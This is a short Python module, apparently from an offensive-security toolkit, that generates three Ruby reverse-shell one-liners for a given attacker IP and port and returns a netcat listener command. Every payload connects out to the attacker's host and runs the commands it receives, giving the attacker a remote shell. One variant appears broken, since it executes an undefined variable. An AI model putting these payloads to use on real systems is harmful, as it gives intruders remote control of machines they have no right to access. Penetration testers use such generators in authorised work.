"""
Ruby reverse shell generators.
Author: Muhammad Shaban
"""


def generate(ip: str, port: int) -> dict:
    """Generate Ruby reverse shell payloads.

    Covers three approaches:
      - TCPSocket with stdin/stdout/stderr redirection
      - Fork + IO.popen command loop
      - Compact socket + popen

    Args:
        ip: Attacker IP address
        port: Listener port

    Returns:
        dict: Mapping of variant names to payload strings
    """
    return {
        "ruby_socket": (
            f"ruby -rsocket -e "
            f"'c=TCPSocket.new(\"{ip}\",{port});"
            f"$stdin.reopen(c);"
            f"$stdout.reopen(c);"
            f"$stderr.reopen(c);"
            f"$stdin.each_line{{|l|l=l.strip;next if l.length==0;"
            f"(IO.popen(l,\"r\"){{|io|c.print io.read}})rescue nil}}'"
        ),
        "ruby_shell": (
            f"ruby -rsocket -e "
            f"'exit if fork;"
            f"c=TCPSocket.new(\"{ip}\",{port});"
            f"loop{{"
            f"c.gets.chomp!;"
            f"IO.popen(cmd,\"r\"){{|io|c.print io.read}}"
            f"rescue nil}}'"
        ),
        "ruby_exec": (
            f"ruby -e "
            f"'require \"socket\";"
            f"exit if fork;"
            f"c=TCPSocket.new(\"{ip}\",{port});"
            f"while(cmd=c.gets);"
            f"IO.popen(cmd,\"r\"){{|io|c.print io.read}};end'"
        ),
    }


def get_listener() -> str:
    """Get the listener command for Ruby shells."""
    return "nc -lvnp {port}"